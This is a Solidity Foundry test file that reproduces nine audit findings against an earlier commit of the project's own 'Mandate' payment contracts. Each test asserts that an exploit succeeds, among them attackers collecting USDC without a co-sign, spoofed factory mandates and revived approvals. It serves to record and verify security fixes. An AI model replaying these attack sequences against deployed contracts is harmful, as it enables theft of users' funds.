// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Base} from "./Base.t.sol";
import {Mandate} from "../src/Mandate.sol";
import {PayeeRegistry} from "../src/PayeeRegistry.sol";

/// Reproductions of the Olympix BugPoCer findings on the scanned commit 3da8e37, written before any fix.
/// Every test here PASSES when the reported behavior is present (it asserts the harmful outcome), and all
/// nine passed on 3da8e37. Findings 5.2.1 and 5.2.2 were already shown by test_F05_OPEN_* and
/// test_F08_OPEN_* in test/OlympixReview.t.sol at that commit.
///
/// This file is kept for the record and is not part of `forge test`: it calls the function signatures of
/// 3da8e37, which the fixes changed. To run it:
///   git show olympix-fixes:contracts/reproductions/TriageOlympix.t.sol > /tmp/TriageOlympix.t.sol
///   git checkout 3da8e378526bc7a59ccc0ec2f64c63b2378ecc85
///   cp /tmp/TriageOlympix.t.sol contracts/test/ && cd contracts && forge test --match-contract TriageOlympix
contract TriageOlympix is Base {
    function _key(address payout, uint32 version) internal pure returns (bytes32) {
        return keccak256(abi.encode(payout, version));
    }

    function _refs(bytes32 ref) internal pure returns (bytes32[] memory refs) {
        refs = new bytes32[](1);
        refs[0] = ref;
    }

    // 5.1.1 Binding version reuse after revoke skips the new-payout co-sign.
    function test_511_VersionReuseAfterRevoke_PaysUnseenBinder() public {
        _onboard(mandate, payeeRef, PAYEE_PK);

        uint64 vu = uint64(block.timestamp + 1 days);
        bytes32 digest = registry.changeDigest(address(mandate), payeeRef, payee, newPayee, 77, vu);
        registry.requestChange(
            address(mandate), payeeRef, newPayee, 77, vu, _sig(PAYEE_PK, digest), _sig(NEW_PAYEE_PK, digest)
        );
        vm.warp(block.timestamp + CHANGE_COOLDOWN); // matured, nobody finalizes
        assertEq(registry.payeeOf(address(mandate), payeeRef).version, 2, "view version");
        assertEq(registry.bindingOf(address(mandate), payeeRef).version, 1, "stored version");

        Mandate.Claim memory c1 = _claim(payeeRef, 100e6, "INV-001", 1);
        _cosign(mandate, c1);
        (Mandate.Outcome o1,) = _settle(mandate, c1, _signClaim(mandate, c1, NEW_PAYEE_PK));
        assertEq(uint256(o1), uint256(Mandate.Outcome.PAYABLE));
        assertEq(mandate.lastPaidVersion(payeeRef), 2, "lastPaidVersion taken from the view");

        vm.prank(approver);
        mandate.revokePayee(payeeRef);
        assertEq(registry.bindingOf(address(mandate), payeeRef).version, 1, "revoke left version at 1");

        _openSlot(mandate, payeeRef);
        _bindWithSig(mandate, payeeRef, ATTACKER_PK, 4242);
        vm.warp(block.timestamp + FIRST_BIND_COOLDOWN);
        assertEq(registry.payeeOf(address(mandate), payeeRef).version, 2, "new binding reuses version 2");

        Mandate.Claim memory c2 = _claim(payeeRef, 1_500e6, "INV-ATTACK", 2);
        uint256 before = usdc.balanceOf(attacker);
        (Mandate.Outcome o2,) = _settle(mandate, c2, _signClaim(mandate, c2, ATTACKER_PK));
        assertEq(uint256(o2), uint256(Mandate.Outcome.PAYABLE), "paid with no co-sign");
        assertEq(usdc.balanceOf(attacker) - before, 1_500e6, "attacker got 1,500 USDC");
        assertEq(mandate.cosignedBy(mandate.claimIdOf(c2)), address(0), "nobody co-signed");
    }

    // 5.1.2 An agent can reopen a slot the owner revoked.
    function test_512_AgentReopensRevokedSlot() public {
        _onboard(mandate, payeeRef, PAYEE_PK);
        vm.prank(owner);
        mandate.revokePayee(payeeRef);

        vm.prank(agent);
        mandate.openSlots(_refs(payeeRef));
        assertEq(
            uint256(registry.payeeOf(address(mandate), payeeRef).state),
            uint256(PayeeRegistry.State.OPEN),
            "agent undid the revocation"
        );
        vm.prank(attacker);
        registry.bind(address(mandate), payeeRef, bytes32(0), 0);
        assertEq(registry.payeeOf(address(mandate), payeeRef).payout, attacker);
    }

    // 5.1.3 (a) A co-sign sent for one binding attaches to a rebind that lands first.
    function test_513a_CosignAttachesToRebind() public {
        _onboard(mandate, payeeRef, PAYEE_PK);
        Mandate.Claim memory c = _claim(payeeRef, 1_000e6, "INV-RACE-REBIND", 1);
        bytes32 claimId = mandate.claimIdOf(c);
        bytes32 reviewedKey = _key(payee, 1);

        vm.prank(owner);
        mandate.revokePayee(payeeRef);
        _openSlot(mandate, payeeRef);
        vm.prank(attacker);
        registry.bind(address(mandate), payeeRef, bytes32(0), 0);

        _cosign(mandate, c); // the approver reviewed (payee, v1)
        assertTrue(mandate.cosignedFor(claimId) != reviewedKey, "co-sign is not for the reviewed binding");
        assertEq(mandate.cosignedFor(claimId), _key(attacker, 2), "it is for the attacker's binding");

        vm.warp(block.timestamp + FIRST_BIND_COOLDOWN);
        uint256 before = usdc.balanceOf(attacker);
        (Mandate.Outcome o,) = _settle(mandate, c, _signClaim(mandate, c, ATTACKER_PK));
        assertEq(uint256(o), uint256(Mandate.Outcome.PAYABLE));
        assertEq(usdc.balanceOf(attacker) - before, 1_000e6);
    }

    // 5.1.3 (b) Same, with a payout change that matures before the co-sign lands.
    function test_513b_CosignAttachesToMaturedChange() public {
        _onboard(mandate, payeeRef, PAYEE_PK);
        Mandate.Claim memory c = _claim(payeeRef, 1_000e6, "INV-RACE-CHANGE", 1);
        bytes32 claimId = mandate.claimIdOf(c);

        uint64 vu = uint64(block.timestamp + 1 days);
        bytes32 digest = registry.changeDigest(address(mandate), payeeRef, payee, newPayee, 11, vu);
        registry.requestChange(
            address(mandate), payeeRef, newPayee, 11, vu, _sig(PAYEE_PK, digest), _sig(NEW_PAYEE_PK, digest)
        );
        vm.warp(block.timestamp + CHANGE_COOLDOWN);

        _cosign(mandate, c); // the approver reviewed (payee, v1)
        assertEq(mandate.cosignedFor(claimId), _key(newPayee, 2), "co-sign attached to the new payout");
        (Mandate.Outcome o,) = _settle(mandate, c, _signClaim(mandate, c, NEW_PAYEE_PK));
        assertEq(uint256(o), uint256(Mandate.Outcome.PAYABLE));
        assertEq(usdc.balanceOf(newPayee), 1_000e6);
    }

    // 5.1.4 One owner key can replace a proven payee, appoint itself approver, and pay out.
    function test_514_OwnerKeyAloneRedirectsAndPays() public {
        _onboard(mandate, payeeRef, PAYEE_PK);
        address rogueAgent = makeAddr("rogueAgent");

        vm.startPrank(owner);
        mandate.setApprover(owner, true); // the owner as its own approver: accepted
        mandate.setAgent(rogueAgent, true);
        mandate.revokePayee(payeeRef);
        mandate.openSlots(_refs(payeeRef));
        mandate.attestPayee(payeeRef, attacker, 0);
        vm.stopPrank();
        vm.warp(block.timestamp + FIRST_BIND_COOLDOWN);

        Mandate.Claim memory c = _claim(payeeRef, 1_000e6, "INV-OWNER", 1);
        vm.prank(owner);
        mandate.cosign(abi.encode(c));
        vm.prank(rogueAgent);
        (Mandate.Outcome o,) = mandate.settle(abi.encode(c), "", DECISION);
        assertEq(uint256(o), uint256(Mandate.Outcome.PAYABLE));
        assertEq(usdc.balanceOf(attacker), 1_000e6, "paid with only the owner key involved");
    }

    // 5.1.5 The owner overwrites a real-account commitment the payee set itself.
    function test_515_OwnerOverwritesPayeeRealAccount() public {
        _onboard(mandate, payeeRef, PAYEE_PK);
        vm.prank(payee);
        registry.setRealAccount(address(mandate), payeeRef, keccak256("payee-real-account"), 1);

        vm.prank(owner);
        mandate.setPayeeRealAccount(payeeRef, keccak256("owner-chosen-account"));
        PayeeRegistry.Binding memory b = registry.bindingOf(address(mandate), payeeRef);
        assertEq(b.realAccountCommit, keccak256("owner-chosen-account"), "payee's commitment replaced");
        assertEq(uint256(b.realProofType), 3, "relabelled payer-attested");
        assertEq(uint256(b.tier), uint256(PayeeRegistry.Tier.PROVEN), "binding still shows PROVEN");
    }

    // 5.2.3 Anyone can create a factory Mandate naming a victim as owner and treasury.
    function test_523_AnyoneCreatesMandateNamingVictim() public {
        address victim = makeAddr("victim");
        address atkAgent = makeAddr("atkAgent");
        address atkApprover = makeAddr("atkApprover");

        Mandate.InitParams memory p = _params(defaultCaps());
        p.owner = victim;
        p.treasury = victim;
        p.agents = new address[](1);
        p.agents[0] = atkAgent;
        p.approvers = new address[](1);
        p.approvers[0] = atkApprover;
        p.firstBindCooldown = 0;

        vm.prank(attacker);
        Mandate spoof = Mandate(factory.createMandate(p));
        assertTrue(factory.isMandate(address(spoof)), "factory vouches for it");
        assertEq(spoof.owner(), victim);
        assertEq(spoof.treasury(), victim);

        // Only if the victim then approves this Mandate does money move.
        usdc.mint(victim, 10_000e6);
        vm.prank(victim);
        usdc.approve(address(spoof), 10_000e6);

        vm.prank(atkAgent);
        spoof.openSlots(_refs(payeeRef));
        vm.prank(attacker);
        registry.bind(address(spoof), payeeRef, bytes32(0), 0);
        Mandate.Claim memory c = _claim(payeeRef, 5_000e6, "INV-SPOOF", 1);
        vm.prank(atkApprover);
        spoof.cosign(abi.encode(c));
        bytes memory sig = _signClaim(spoof, c, ATTACKER_PK);
        vm.prank(atkAgent);
        (Mandate.Outcome o,) = spoof.settle(abi.encode(c), sig, DECISION);
        assertEq(uint256(o), uint256(Mandate.Outcome.PAYABLE));
        assertEq(usdc.balanceOf(attacker), 5_000e6, "victim's approval was spendable by the attacker's roles");
    }

    // 5.2.4 A removed approver's old co-sign counts again when the approver is re-added.
    function test_524_RemovedApproverCosignRevives() public {
        _onboard(mandate, payeeRef, PAYEE_PK);
        Mandate.Claim memory c = _claim(payeeRef, 1_000e6, "INV-REVIVE", 1);
        bytes memory sig = _signClaim(mandate, c, PAYEE_PK);
        _cosign(mandate, c);

        vm.prank(owner);
        mandate.setApprover(approver, false);
        (Mandate.Outcome o1,) = _settle(mandate, c, sig);
        assertEq(uint256(o1), uint256(Mandate.Outcome.ESCALATED), "ignored while removed");

        vm.prank(owner);
        mandate.setApprover(approver, true);
        (Mandate.Outcome o2,) = _settle(mandate, c, sig);
        assertEq(uint256(o2), uint256(Mandate.Outcome.PAYABLE), "old co-sign revived, no new approval");
    }

    // 5.2.5 The owner lifts the co-sign threshold at once; above-threshold claims then need no co-sign.
    function test_525_OwnerLiftsThresholdInstantly() public {
        _onboard(mandate, payeeRef, PAYEE_PK);
        Mandate.Claim memory c1 = _claim(payeeRef, 100e6, "INV-FIRST", 1);
        _cosign(mandate, c1);
        _settle(mandate, c1, _signClaim(mandate, c1, PAYEE_PK));

        Mandate.Claim memory c2 = _claim(payeeRef, 3_000e6, "INV-BIG", 2);
        bytes memory sig = _signClaim(mandate, c2, PAYEE_PK);
        (Mandate.Outcome o1, Mandate.Reason r1) = _settle(mandate, c2, sig);
        assertOutcome(o1, r1, Mandate.Outcome.ESCALATED, Mandate.Reason.NEEDS_COSIGN_ABOVE_THRESHOLD);

        Mandate.Caps memory k = defaultCaps();
        k.coSignThreshold = type(uint128).max;
        vm.prank(owner);
        mandate.setCaps(address(usdc), k);
        (Mandate.Outcome o2,) = _settle(mandate, c2, sig);
        assertEq(uint256(o2), uint256(Mandate.Outcome.PAYABLE), "no co-sign needed any more");
    }
}
